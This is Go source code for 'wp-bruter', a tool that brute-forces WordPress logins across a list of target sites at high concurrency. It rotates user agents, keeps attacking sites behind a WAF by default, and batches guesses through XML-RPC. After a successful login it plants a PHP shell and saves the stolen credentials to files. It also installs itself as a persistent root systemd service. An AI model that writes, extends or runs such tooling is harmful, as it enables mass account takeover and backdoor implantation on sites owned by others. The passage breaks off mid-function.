package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"hash/fnv"
	"math/rand"
	"net"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"runtime"
	"runtime/debug"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unicode/utf8"

	"github.com/fatih/color"
	"github.com/valyala/fasthttp"
	"golang.org/x/term"
)

// ============================================================================
// CONFIG
// ============================================================================

var (
	sitesFile    = flag.String("sites", "/root/wordpress.txt", "File containing WordPress sites")
	passListFile = flag.String("passlist", "pass.txt", "File containing passwords")
	outputFile   = flag.String("output", "results.txt", "Output file for valid credentials")
	logFile      = flag.String("log", "", "Log file for debug output (empty = stderr)")
	minWorkers   = flag.Int("min-workers", 100, "Minimum concurrent workers")
	maxWorkers   = flag.Int("max-workers", 1000, "Maximum concurrent workers")
	maxActive    = flag.Int("max-active-sites", 100, "Max sites brute-forced concurrently")
	timeoutSec   = flag.Int("timeout", 6, "Request timeout in seconds")
	verbose      = flag.Bool("verbose", false, "Show progress output")
	debugFlag    = flag.Bool("debug", false, "Debug mode - show all attempts")
	skipWaf      = flag.Bool("skip-waf", false, "Skip WAF-detected sites in pre-flight instead of attacking them (abandoned anyway once slow or blocked)")
	slowThresh   = flag.Int("slow-threshold", 8000, "Treat response >Xms as throttling")
	maxAttempts  = flag.Int("max-attempts", 0, "Max attempts per site (0=unlimited)")
	memLimitMB   = flag.Int("mem-limit", 0, "Soft memory limit in MB (0 = auto-detect from cgroup)")
	scanOnly     = flag.Bool("scan", false, "Scan mode - only check which sites are vulnerable")
	scanOutput   = flag.String("scan-output", "clean.txt", "Output file for scannable sites")

	progressFile = flag.String("progress", "progress.txt", "Checkpoint file — survives OOM kills for auto-resume")
	statusFile   = flag.String("status", "", "Progress marker file, done/total (empty = status.txt beside the progress file)")
	statusOnly   = flag.Bool("status-only", false, "Write the done/total marker and exit")

	noResume     = flag.Bool("no-resume", false, "Start fresh, ignore checkpoint file")
	retryFailed  = flag.Bool("retry-failed", true, "Retry sites that previously ended in a retryable state")
	uninstall    = flag.Bool("uninstall", false, "Stop service, remove everything, exit")
	installFlag  = flag.Bool("install", false, "Install as systemd service and exit")
	noInstall    = flag.Bool("no-install", false, "Run even when not the installed copy (no auto-install)")
	diagEnabled  = flag.Bool("diag", true, "Write the diagnostic log (buffered)")
	diagFile     = flag.String("diag-file", "", "Diagnostic log path (empty = <app dir>/debug.log)")
	verifyTLS    = flag.Bool("verify-tls", false, "Verify TLS certificates (default off: many targets have broken chains)")
	prepWorkersF = flag.Int("prep-workers", 0, "Pre-flight workers (0 = auto from CPU)")
	autoRun      = flag.Bool("auto", false, "Walk every phase and sweep automatically (default for a bare ./wp-bruter)")
	sweeps       = flag.Int("sweeps", 1, "Sweeps in auto mode; stops early once progress stalls")
	phaseList    = flag.String("phase-list", "300,800,0", "Attempt caps per phase in auto mode")
	useXMLRPC    = flag.Bool("xmlrpc", false, "Use /xmlrpc.php system.multicall, fall back to /wp-login.php per site")
	xmlrpcBatch  = flag.Int("xmlrpc-batch", 50, "Passwords per XML-RPC multicall request")
	p2sEnabled   = flag.Bool("p2s", true, "Plant a PHP shell after a verified login and append it to shells.txt")
)

var logOutput *os.File
var debugLog *os.File
var diagPath string

// diagLog is buffered: every worker shares one file descriptor, and an fsync
// per line serialized the whole pool on internal/poll's FD mutex. Lines go to
// a channel and a single flusher writes+syncs them in batches.
var (
	diagCh   chan string
	diagWg   sync.WaitGroup
	diagDrop atomic.Int64
)

func logPrintf(format string, args ...interface{}) {
	if logOutput != nil {
		fmt.Fprintf(logOutput, format, args...)
	} else {
		fmt.Fprintf(os.Stderr, format, args...)
	}
}

func diagLog(level, site, msg string) {
	if diagCh == nil {
		return
	}
	line := time.Now().Format("15:04:05") + " [" + level + "] " + site + " | " + msg + "\n"
	select {
	case diagCh <- line:
	default:
		diagDrop.Add(1) // never block a worker on logging
	}
}

// diagWriter drains the buffer, writes it in batches and syncs at most five
// times per second. A crash can lose up to ~200 ms of diagnostics; that is a
// deliberate trade for throughput.
func diagWriter() {
	defer diagWg.Done()
	buf := make([]byte, 0, 64<<10)
	t := time.NewTicker(200 * time.Millisecond)
	defer t.Stop()
	var written int64
	flush := func() {
		if len(buf) > 0 && debugLog != nil {
			n, _ := debugLog.Write(buf)
			written += int64(n)
			debugLog.Sync()
			buf = buf[:0]
		}
		if written > 128<<20 && debugLog != nil {
			// Size rotation at runtime: the per-open check alone let a single
			// long phase write 10 GB.
			debugLog.Close()
			os.Rename(diagPath, diagPath+".1")
			if f, err := os.OpenFile(diagPath, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644); err == nil {
				debugLog = f
				written = 0
			}
		}
		if n := diagDrop.Swap(0); n > 0 && debugLog != nil {
			fmt.Fprintf(debugLog, "[%s] [DIAG] dropped %d lines (buffer full)\n",
				time.Now().Format("15:04:05"), n)
		}
	}
	for {
		select {
		case <-t.C:
			// Drain everything that accumulated, then flush once.
			for {
				select {
				case l, ok := <-diagCh:
					if !ok {
						flush()
						return
					}
					buf = append(buf, l...)
					if len(buf) >= 48<<10 {
						flush()
					}
				default:
					flush()
					goto wait
				}
			}
		wait:
		}
	}
}

// openDiagLog opens (and rotates) the diagnostic log. Returns false when the
// log is disabled or cannot be opened.
func openDiagLog(path string) bool {
	if !*diagEnabled {
		return false
	}
	// Rotate by size so an unattended pass cannot fill the disk. One old
	// generation is kept.
	if info, err := os.Stat(path); err == nil && info.Size() > 128<<20 {
		os.Rename(path, path+".1")
	}
	f, err := os.OpenFile(path, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Warning: cannot open %s: %v\n", path, err)
		return false
	}
	debugLog = f
	diagCh = make(chan string, 8192)
	diagWg.Add(1)
	go diagWriter()
	return true
}

func closeDiagLog() {
	if diagCh != nil {
		close(diagCh)
		diagWg.Wait()
	}
	if debugLog != nil {
		debugLog.Sync()
		debugLog.Close()
		debugLog = nil
	}
}

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Safari/604.1",
}

// ============================================================================
// STATE
// ============================================================================

type Result struct {
	Site     string
	Username string
	Password string
}

type Cred struct{ User, Pass string }

type Attempt struct {
	Job  *SiteJob
	User string
	Pass string
	// Creds is set for one XML-RPC multicall chunk; len(Creds) > 1 means the
	// attempt carries a whole batch and User/Pass are unused.
	Creds []Cred
}

// SiteJob is one site being brute-forced. A job ends when:
//   - a credential is verified (logged-in cookie / 302 to wp-admin) -> "verified_success"
//   - the site blocks us (403/406/429/503/waf/slow)  -> stop reason
//   - the network fails repeatedly                   -> "network_error"
//   - the attempt budget or candidate list runs out  -> "attempt_limit"/"candidates_exhausted"
type SiteJob struct {
	Site      string
	Aliases   []string // input URLs replaced by a scheme fallback, checkpointed with the job
	Cookies   string   // session cookies from the pre-flight GET, reused for every attempt
	UserAgent string
	Offset    int // candidate index to resume from (breadth passes)
	Users     []string
	Passwords []string

	queued     atomic.Int64
	inflight   atomic.Int64
	fed        atomic.Bool
	cracked    atomic.Bool
	stopped    atomic.Bool
	reason     atomic.Value // string
	consecErrs atomic.Int32
	blocks     atomic.Int32

	xmlrpc    atomic.Bool
	xmlMethod string // wp.getUsersBlogs or blogger.getUsersBlogs

	quit     chan struct{}
	quitOnce sync.Once
}

func (j *SiteJob) stop(reason string) {
	if j.stopped.CompareAndSwap(false, true) {
		j.reason.Store(reason)
		j.quitOnce.Do(func() { close(j.quit) })
	}
}

// queuedInt is the number of candidates handed to the queue so far.
func (j *SiteJob) queuedInt() int { return int(j.queued.Load()) }

// done is true once no worker still holds an attempt for this job.
func (j *SiteJob) done() bool {
	if j.inflight.Load() != 0 {
		return false
	}
	return j.stopped.Load() || j.fed.Load()
}

func (j *SiteJob) outcome() string {
	// Checked first: a success can race with the third consecutive network
	// error of attempts that were already in flight, and stop() may have
	// recorded the transient reason before the success path got there.
	if j.cracked.Load() {
		return "verified_success"
	}
	if j.stopped.Load() {
		if r := j.reason.Load(); r != nil {
			return r.(string)
		}
		return "cancelled"
	}
	if *maxAttempts > 0 && j.queued.Load() >= int64(*maxAttempts)-int64(j.Offset) {
		return "attempt_limit"
	}
	return "candidates_exhausted"
}

type Stats struct {
	requests  atomic.Int64
	errors    atomic.Int64
	successes atomic.Int64
	attempts  atomic.Int64
	cracked   atomic.Int64
	completed atomic.Int64
	skipped   atomic.Int64
	// Latency is tracked cumulatively for the status marker and per 100ms
	// window for the throttle.
	latencySum atomic.Int64
	latencyN   atomic.Int64
	winSum     atomic.Int64
	winN       atomic.Int64
	statusSum  atomic.Int64
	statusN    atomic.Int64
}

var (
	stats         Stats
	startTime     time.Time
	httpClient    *fasthttp.Client
	basePasses    []string
	targetWorkers atomic.Int64
	liveWorkers   atomic.Int64
	memLimit      int64
	cgroupLimit   int64 // full cgroup limit (not the 75% soft cap)

	attemptQueue chan *Attempt
	results      chan Result
	workerStop   chan struct{}
	workerWg     sync.WaitGroup

	progressMu    sync.Mutex
	progressOut   *os.File
	resumeOffsets = map[string]int{}

	pidPath string

	outcomeMu sync.Mutex
	outcomes  = map[string]int64{}
)

const workersPerSite = 10

// ============================================================================
// MAIN
// ============================================================================

func main() {
	cmd := ""
	if len(os.Args) > 1 && isControlCommand(os.Args[1]) {
		cmd = os.Args[1]
		flag.CommandLine.Parse(os.Args[2:])
	} else {
		flag.Parse()
	}

	if cmd != "" {
		runControl(cmd)
		return
	}

	if *statusOnly {
		writeStatusSnapshot(*sitesFile, *progressFile, "phase_done")
		return
	}

	// Explicit lifecycle flags win over the supervisor: `--install` on a box
	// without a list yet must still install, and `--uninstall` must not start
	// a sweep first.
	if *uninstall {
		runUninstall()
		return
	}
	if *installFlag {
		runInstall()
		return
	}

	if wantsSupervisor(flag.Args()) {
		runSupervised()
		return
	}

	// Auto-detect environment & installation state
	checkAndInitialize()
	if pidPath != "" {
		defer os.Remove(pidPath)
	}

	if !*noInstall && !isInstalledCopy() {
		runInstall()
		return
	}

	// autoTune first, then clamp: doing it the other way round let a small
	// explicit -max-workers be silently overridden by the RAM-derived minimum.
	autoTune()

	if *minWorkers < 1 {
		*minWorkers = 1
	}
	if *maxWorkers < *minWorkers {
		*maxWorkers = *minWorkers
	}

	// A slow threshold at or above the request timeout can never trigger:
	// the request fails first. Cap it to the timeout budget.
	if !flagSet("slow-threshold") && *slowThresh > *timeoutSec*1000 {
		*slowThresh = *timeoutSec * 1000
	}

	if *logFile != "" {
		f, err := os.Create(*logFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Error creating log file: %v\n", err)
			os.Exit(1)
		}
		logOutput = f
		defer logOutput.Close()
	}

	initMemoryLimit()

	rawSites, err := readLines(*sitesFile)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error reading sites: %v\n", err)
		os.Exit(1)
	}
	sites := dedupeSites(rawSites)

	// Keep a done/total marker so an operator (and monitor.sh) can see whether
	// a run is still going or has finished without opening the ledger.
	finishStatus := startStatusWriter()
	defer finishStatus("phase_done")

	if *scanOnly {
		runScanMode(sites)
		return
	}

	// Resume: skip sites already checkpointed as finished in previous runs.
	// Rows are "site<TAB>status<TAB>offset"; bare legacy rows count as
	// finished. Sites that ended in a transient state (network, WAF, slow,
	// attempt cap) are requeued instead of being lost forever; an attempt cap
	// also remembers where the deeper pass has to continue.
	if !*noResume {
		if done := loadProgress(*progressFile); len(done) > 0 {
			before := len(sites)
			var remaining []string
			retried := 0
			deferred := 0
			for _, s := range sites {
				e, seen := done[progressKey(s)]
				switch {
				case !seen:
					remaining = append(remaining, s)
				case retryableStatus(e.status):
					// Belongs to a deeper pass: leave it for the phase whose
					// cap it has not reached yet, so the pre-check is not
					// repeated for every site on every phase.
					// Rows that never got attempts (dead/blocked) are pure
					// pre-flight churn: leave them to the final pass too.
					if *maxAttempts > 0 && (e.offset >= *maxAttempts || e.offset == 0) {
						deferred++
						continue
					}
					remaining = append(remaining, s)
					retried++
					if e.offset > 0 {
						resumeOffsets[s] = e.offset
					}
				}
			}
			if deferred > 0 {
				logPrintf("phase: %d sites deferred to a deeper pass\n", deferred)
			}
			sites = remaining
			finished := before - len(sites) - deferred
			logPrintf("resume: %d already finished, %d requeued as retryable, %d deferred, %d new — %d to run\n",
				finished, retried, deferred, len(sites)-retried, len(sites))
			if len(sites) == 0 {
				fmt.Println("all sites already processed (use --no-resume to start fresh)")
				return
			}
		}
	}
	if pf, err := os.OpenFile(*progressFile, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600); err == nil {
		progressOut = pf
		defer progressOut.Close()
	}

	basePasses, err = readWords(*passListFile)
	if err != nil {
		// Try to auto-download from GitHub
		fmt.Fprintf(os.Stderr, "⚠️  Pass file not found: %s\n", *passListFile)
		fmt.Fprintf(os.Stderr, "📥 Attempting to download from GitHub...\n")
		if err := downloadPassFile(*passListFile); err != nil {
			fmt.Fprintf(os.Stderr, "❌ Failed to download: %v\n", err)
			fmt.Fprintf(os.Stderr, "Error reading passwords: %v\n", err)
			os.Exit(1)
		}
		// Try again after download
		basePasses, err = readWords(*passListFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Error reading downloaded passwords: %v\n", err)
			os.Exit(1)
		}
		fmt.Fprintf(os.Stderr, "✅ Successfully downloaded pass.txt\n")
	}
	if len(basePasses) == 0 {
		fmt.Fprintf(os.Stderr, "Warning: password list %s is empty\n", *passListFile)
	}

	httpClient = newHTTPClient()

	targetWorkers.Store(int64(*maxWorkers))
	attemptQueue = make(chan *Attempt, turboQueueSize())
	results = make(chan Result, 256)
	workerStop = make(chan struct{})
	startTime = time.Now()

	ctx, stopSignals := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stopSignals()

	if *verbose {
		logPrintf("start: %d sites (%d unique), %d base passwords, workers %d-%d\n",
			len(rawSites), len(sites), len(basePasses), *minWorkers, *maxWorkers)
	}

	// Result writer: append, never truncate previous runs.
	out, err := os.OpenFile(*outputFile, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error opening output file: %v\n", err)
		os.Exit(1)
	}
	crackedPath := filepath.Join(appDir(), "creds.txt")
	crackedFile, err := os.OpenFile(crackedPath, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Warning: cannot open %s: %v\n", crackedPath, err)
	}
	if *p2sEnabled {
		shellsOut = openShellsFile()
	}
	diagPath = *diagFile
	if diagPath == "" {
		diagPath = filepath.Join(appDir(), "debug.log")
	}
	if openDiagLog(diagPath) {
		fmt.Fprintf(debugLog, "\n=== SESSION START %s ===\n", time.Now().Format("2006-01-02 15:04:05"))
		fmt.Fprintf(debugLog, "Sites: %d | Passwords: %d | Workers: %d-%d\n\n", len(sites), len(basePasses), *minWorkers, *maxWorkers)
	}

	var resWg sync.WaitGroup
	var feedWg sync.WaitGroup
	resWg.Add(1)
	go func() {
		defer resWg.Done()
		defer crackedFile.Close()
		green := color.New(color.FgGreen).SprintFunc()
		for r := range results {
			out.WriteString(fmt.Sprintf("%s | %s | %s | VERIFIED\n", r.Site, r.Username, r.Password))
			out.Sync()
			if crackedFile != nil {
				crackedFile.WriteString(fmt.Sprintf("%s | %s | %s\n", r.Site, r.Username, r.Password))
				crackedFile.Sync()
			}
			diagLog("CRACKED", r.Site, fmt.Sprintf("user=%s | pass=%s", r.Username, r.Password))
			logPrintf("\r\033[K%s CRACKED %s/wp-admin/ | %s | %s\n",
				green("✓"), r.Site, r.Username, r.Password)
			if *p2sEnabled {
				plantShell(r)
			}
		}
	}()

	go workerSpawner()
	go adjuster()
	go memoryWatchdog()
	go displayProgress(len(sites))

	// Feed site names; stops early on Ctrl-C.
	siteCh := make(chan string, 256)
	go func() {
		defer close(siteCh)
		for _, s := range sites {
			select {
			case siteCh <- s:
			case <-ctx.Done():
				return
			}
		}
	}()

	// Pipelined site preparer: pre-checks sites and enumerates users in parallel
	// so slow, dead, or protected sites never stall the scheduler loop.
	// Aggressive: use many prep workers to feed the job queue fast
	prepWorkers := *prepWorkersF
	if prepWorkers <= 0 {
		prepWorkers = min(max(runtime.NumCPU()*64, 128), 512)
	}
	// A prepared job owns its whole candidate slice, so this buffer is the
	// real memory reservoir; keep it near the prep fan-out rather than huge.
	jobCh := make(chan *SiteJob, max(min(prepWorkers*2, 256), 64))
	var prepWg sync.WaitGroup
	for i := 0; i < prepWorkers; i++ {
		prepWg.Add(1)
		go func() {
			defer prepWg.Done()
			for site := range siteCh {
				if ctx.Err() != nil {
					return
				}
				if job := prepareJob(site); job != nil {
					select {
					case jobCh <- job:
					case <-ctx.Done():
						return
					}
				}
			}
		}()
	}
	go func() {
		prepWg.Wait()
		close(jobCh)
	}()

	// Scheduler: keep a bounded number of sites active.
	active := make(map[string]*SiteJob)
	for {
		for s, j := range active {
			if j.done() {
				outcome := j.outcome()
				stats.completed.Add(1)
				recordOutcome(outcome)
				markDone(j.Site, outcome, j.Offset+j.queuedInt())
				for _, alias := range j.Aliases {
					markDone(alias, outcome, j.Offset+j.queuedInt())
				}
				if *debugFlag {
					logPrintf("[DONE] %s: %s (%d attempts)\n", j.Site, outcome, j.queued.Load())
				}
				delete(active, s)
			}
		}

		if ctx.Err() != nil {
			for _, j := range active {
				j.stop("cancelled")
			}
			jobCh = nil
		}

		capacity := activeSiteCapacity()
		for len(active) < capacity && jobCh != nil {
			select {
			case job, ok := <-jobCh:
				if !ok {
					jobCh = nil
					continue
				}
				active[job.Site] = job
				feedWg.Add(1)
				go func() { defer feedWg.Done(); feedAttempts(job) }()
			default:
				goto FILLED
			}
		}
	FILLED:

		if jobCh == nil && len(active) == 0 {
			break
		}

		if len(active) == 0 && jobCh != nil {
			select {
			case job, ok := <-jobCh:
				if !ok {
					jobCh = nil
					continue
				}
				active[job.Site] = job
				feedWg.Add(1)
				go func() { defer feedWg.Done(); feedAttempts(job) }()
			case <-time.After(10 * time.Millisecond): // faster polling when idle
			case <-ctx.Done():
			}
			continue
		}

		time.Sleep(10 * time.Millisecond) // tighter loop
	}

	// Drain: wait for feeders first (they may still be sending), then stop the
	// workers and let them consume what is left.
	feedWg.Wait()
	close(attemptQueue)
	// Let the workers empty what is still queued (a job can stop on
	// attempt_limit in the same instant its last batch was handed over), then
	// retire them. Without this the tail of the queue is dropped.
	for deadline := time.Now().Add(time.Duration(*timeoutSec)*2*time.Second + 5*time.Second); time.Now().Before(deadline); {
		if len(attemptQueue) == 0 {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	close(workerStop)
	workerWg.Wait()
	close(results)
	resWg.Wait()
	p2sWg.Wait()
	if shellsOut != nil {
		shellsOut.Close()
	}
	closeDiagLog()
	out.Close()

	elapsed := time.Since(startTime)
	reqs := stats.requests.Load()
	logPrintf("\r\033[K")
	fmt.Printf("done in %s | cracked=%d completed=%d skipped=%d attempts=%d requests=%d (%.0f/s)\n",
		elapsed.Round(time.Second), stats.cracked.Load(), stats.completed.Load(),
		stats.skipped.Load(), stats.attempts.Load(), reqs, float64(reqs)/elapsed.Seconds())
	if summary := outcomeSummary(); summary != "" {
		fmt.Printf("outcomes: %s\n", summary)
	}
}

// ============================================================================
// SELF-INSTALL
// ============================================================================

const installDir = "/opt/wp-bruter"

// checkAndInitialize detects environment & installation state
func checkAndInitialize() {
	// Detect if running on a server (typical deployment paths)
	isServer := false
	for _, path := range []string{"/opt/", "/usr/local/", "/srv/"} {
		wd, _ := os.Getwd()
		if strings.Contains(wd, path) {
			isServer = true
			break
		}
	}

	currentPath := filepath.Dir(mustExe())

	// Keep the PID file next to the binary: /tmp is world-writable and shared
	// between unrelated copies.
	pidPath = filepath.Join(currentPath, "wp-bruter.pid")
	checkRunningInstance()

	// Check for old installation to migrate
	oldPaths := []string{"/opt/wp-bruter", "/usr/local/wp-bruter", "/root/wp-bruter"}

	for _, oldPath := range oldPaths {
		if oldPath != currentPath {
			if info, err := os.Stat(oldPath); err == nil && info.IsDir() {
				// Found old installation
				if isServer {
					migrateOldInstallation(oldPath, currentPath)
				}
			}
		}
	}

	// Auto-create necessary directories
	os.MkdirAll(currentPath, 0o755)
}

// checkRunningInstance refuses to start when another copy is alive and records
// our own PID. main removes the file on exit, so a reused PID cannot block a
// later run.
func checkRunningInstance() {
	if data, err := os.ReadFile(pidPath); err == nil {
		if pid, err := strconv.Atoi(strings.TrimSpace(string(data))); err == nil {
			if pidIsOurs(pid) {
				fmt.Fprintf(os.Stderr, "⚠️  Instance already running (PID %d)\n", pid)
				os.Exit(1)
			}
			os.Remove(pidPath) // stale
		}
	}
	os.WriteFile(pidPath, []byte(strconv.Itoa(os.Getpid())), 0o644)
}

// pidIsOurs reports whether pid is a live copy of this program. Signal 0 alone
// also succeeds for zombies and for unrelated processes that reused the PID, so
// on Linux the command line is checked as well.
func pidIsOurs(pid int) bool {
	proc, err := os.FindProcess(pid)
	if err != nil || proc.Signal(syscall.Signal(0)) != nil {
		return false
	}
	if b, err := os.ReadFile(fmt.Sprintf("/proc/%d/cmdline", pid)); err == nil {
		// A zombie has an empty cmdline (and would otherwise block forever).
		return strings.Contains(string(b), "wp-bruter")
	}
	return true // no procfs (macOS, BSD)
}

// migrateOldInstallation copies important files from old location
func migrateOldInstallation(oldPath, newPath string) {
	fmt.Fprintf(os.Stderr, "🔄 Migrating from %s → %s\n", oldPath, newPath)

	files := []string{"pass.txt", "wordpress.txt", "progress.txt", "results.txt"}
	for _, f := range files {
		src := filepath.Join(oldPath, f)
		dst := filepath.Join(newPath, f)

		// Never clobber live state: an old directory that lingers next to the
		// current install used to replace progress/results on every start.
		if info, err := os.Stat(dst); err == nil && info.Size() > 0 {
			continue
		}
		if info, err := os.Stat(src); err == nil && info.Size() > 0 {
			if data, err := os.ReadFile(src); err == nil {
				os.WriteFile(dst, data, 0o644)
				fmt.Fprintf(os.Stderr, "  ✓ Migrated %s\n", f)
			}
		}
	}
}

// appDir is the directory holding the running binary. Runtime state (pid file,
// creds, diagnostic log) lives beside the binary, not in the cwd or /tmp.
func appDir() string {
	return filepath.Dir(mustExe())
}

// recordOutcome tallies a finished site by outcome for the final summary.
func recordOutcome(outcome string) {
	if outcome == "" {
		outcome = "done"
	}
	outcomeMu.Lock()
	outcomes[outcome]++
	outcomeMu.Unlock()
}

// outcomeSummary renders the tallies, sorted, for the run summary line.
func outcomeSummary() string {
	outcomeMu.Lock()
	defer outcomeMu.Unlock()
	if len(outcomes) == 0 {
		return ""
	}
	keys := make([]string, 0, len(outcomes))
	for k := range outcomes {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	parts := make([]string, 0, len(keys))
	for _, k := range keys {
		parts = append(parts, fmt.Sprintf("%s=%d", k, outcomes[k]))
	}
	return strings.Join(parts, " ")
}

func mustExe() string {
	exe, err := os.Executable()
	if err != nil {
		exe, _ = filepath.Abs(os.Args[0])
	}
	return exe
}

// isInstalledCopy returns true when we're running as the installed binary.
func isInstalledCopy() bool {
	self, err := os.Executable()
	if err != nil {
		return false
	}
	real, err := filepath.EvalSymlinks(self)
	if err != nil {
		real = self
	}
	return real == installDir+"/wp-bruter"
}

const serviceFile = `[Unit]
Description=WordPress Bruter
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=600
StartLimitBurst=100

[Service]
Type=simple
WorkingDirectory=%[1]s
EnvironmentFile=-%[1]s/config.env
ExecStart=%[1]s/wp-bruter \
    -auto \
    -sites %[1]s/wordpress.txt \
    -passlist %[1]s/pass.txt \
    -output %[1]s/results.txt \
    -progress %[1]s/progress.txt \
    $EXTRA_ARGS

Restart=on-failure
RestartSec=3
OOMPolicy=continue
OOMScoreAdjust=-500
LimitNOFILE=1048576
LimitNPROC=65535

StandardOutput=journal
StandardError=journal
SyslogIdentifier=wp-bruter

[Install]
WantedBy=multi-user.target
`

// The unit carries concrete paths, so config.env is only for extra flags and
// can never leave systemd passing an empty -sites argument.
const defaultConfigEnv = `# Extra flags appended to ExecStart, e.g.: -skip-waf -timeout 8
EXTRA_ARGS=
`

// copyFileAtomic writes src beside dst and renames it into place, so a reader
// never sees a half-written file.
func copyFileAtomic(src, dst string, mode os.FileMode) error {
	data, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	tmp := dst + ".new"
	if err := os.WriteFile(tmp, data, mode); err != nil {
		return err
	}
	return os.Rename(tmp, dst)
}

// establishInstall makes the install self-contained: binary, target list,
// password list and unit all get real files under installDir. A later run from
// /root (or a reboot) can therefore never break a working service.
func establishInstall(self, sites string) error {
	if err := os.MkdirAll(installDir, 0o755); err != nil {
		return err
	}

	dst := filepath.Join(installDir, "wp-bruter")
	if self != dst {
		if err := copyFileAtomic(self, dst, 0o755); err != nil {
			return fmt.Errorf("install binary: %w", err)
		}
		fmt.Printf("✓ binary → %s\n", dst)
	} else {
		fmt.Println("✓ binary already in place")
	}

	sitesDst := filepath.Join(installDir, "wordpress.txt")
	if sites != sitesDst {
		if err := copyFileAtomic(sites, sitesDst, 0o600); err != nil {
			return fmt.Errorf("install target list: %w", err)
		}
		fmt.Printf("✓ target list → %s\n", sitesDst)
	}

	// Password list: an explicit -passlist wins, otherwise take the one next
	// to the binary. Missing is not fatal — the child downloads it at runtime.
	passDst := filepath.Join(installDir, "pass.txt")
	switch {
	case flagSet("passlist") && *passListFile != passDst:
		if err := copyFileAtomic(*passListFile, passDst, 0o600); err != nil {
			return fmt.Errorf("install password list: %w", err)
		}
		fmt.Printf("✓ password list → %s\n", passDst)
	case !fileExists(passDst):
		src := filepath.Join(filepath.Dir(self), "pass.txt")
		if src != passDst && copyFileAtomic(src, passDst, 0o600) == nil {
			fmt.Printf("✓ password list → %s\n", passDst)
		}
	}

	cfgPath := filepath.Join(installDir, "config.env")
	cfg := defaultConfigEnv
	if existing, err := os.ReadFile(cfgPath); err == nil {
		// Older installs used these path vars; the unit now carries concrete
		// paths, so keep only the operator's EXTRA_ARGS.
		for _, line := range strings.Split(string(existing), "\n") {
			trim := strings.TrimSpace(line)
			if strings.HasPrefix(trim, "EXTRA_ARGS=") {
				cfg = "# Extra flags appended to ExecStart, e.g.: -skip-waf -timeout 8\n" + trim + "\n"
				break
			}
		}
	}
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o600); err != nil {
		return fmt.Errorf("write config: %w", err)
	}

	if err := os.WriteFile(servicePath, []byte(fmt.Sprintf(serviceFile, installDir)), 0o644); err != nil {
		return fmt.Errorf("write unit: %w", err)
	}
	// Bare `wp-bruter status|stop|start` from any directory.
	const link = "/usr/local/bin/wp-bruter"
	if real, err := os.Readlink(link); err != nil || real != dst {
		_ = os.Remove(link)
		_ = os.MkdirAll(filepath.Dir(link), 0o755)
		_ = os.Symlink(dst, link)
	}
	fmt.Printf("✓ %s\n", servicePath)
	return nil
}

func fileExists(path string) bool {
	_, err := os.Stat(path)
	return err == nil
}

// startService reloads, enables and restarts the unit, then proves it is
// actually active instead of claiming success blindly.
func startService() error {
	exec.Command("systemctl", "daemon-reload").Run()
	if out, err := exec.Command("systemctl", "enable", "wp-bruter.service").CombinedOutput(); err != nil {
		return fmt.Errorf("systemctl enable failed: %v: %s", err, strings.TrimSpace(string(out)))
	}
	if out, err := exec.Command("systemctl", "restart", "wp-bruter.service").CombinedOutput(); err != nil {
		return fmt.Errorf("systemctl restart failed: %v: %s", err, strings.TrimSpace(string(out)))
	}
	deadline := time.Now().Add(8 * time.Second)
	for time.Now().Before(deadline) {
		out, err := exec.Command("systemctl", "is-active", "wp-bruter.service").Output()
		if err == nil && strings.TrimSpace(string(out)) == "active" {
			return nil
		}
		time.Sleep(400 * time.Millisecond)
	}
	logs, _ := exec.Command("journalctl", "-u", "wp-bruter.service", "-n", "20", "--no-pager").CombinedOutput()
	return fmt.Errorf("service did not stay active\n%s", strings.TrimSpace(string(logs)))
}

func runInstall() {
	// Must be root
	if os.Getuid() != 0 {
		self, _ := os.Executable()
		fmt.Fprintf(os.Stderr, "Need root. Run:\n  sudo %s --install\n", self)
		os.Exit(1)
	}

	self, err := os.Executable()
	if err != nil {
		fmt.Fprintf(os.Stderr, "cannot find own binary: %v\n", err)
		os.Exit(1)
	}

	sites, err := resolveList()
	if err != nil {
		fmt.Fprintf(os.Stderr, "✗ %v\n", err)
		fmt.Fprintln(os.Stderr, "  drop wordpress.txt beside the binary or in /root, or pass -sites")
		os.Exit(1)
	}
	if sites, err = filepath.Abs(sites); err != nil {
		fmt.Fprintf(os.Stderr, "cannot resolve list path: %v\n", err)
		os.Exit(1)
	}

	fmt.Println("=== wp-bruter install ===")
	if err := establishInstall(self, sites); err != nil {
		fmt.Fprintf(os.Stderr, "✗ %v\n", err)
		os.Exit(1)
	}
	if err := startService(); err != nil {
		fmt.Fprintf(os.Stderr, "✗ %v\n", err)
		os.Exit(1)
	}

	// Verify
	fmt.Println("")
	fmt.Println("✓ service active — SSH may be closed now")
	if data, err := os.ReadFile(filepath.Join(installDir, "wordpress.txt")); err == nil {
		fmt.Printf("  %d sites queued\n", len(strings.Split(strings.TrimSpace(string(data)), "\n")))
	}
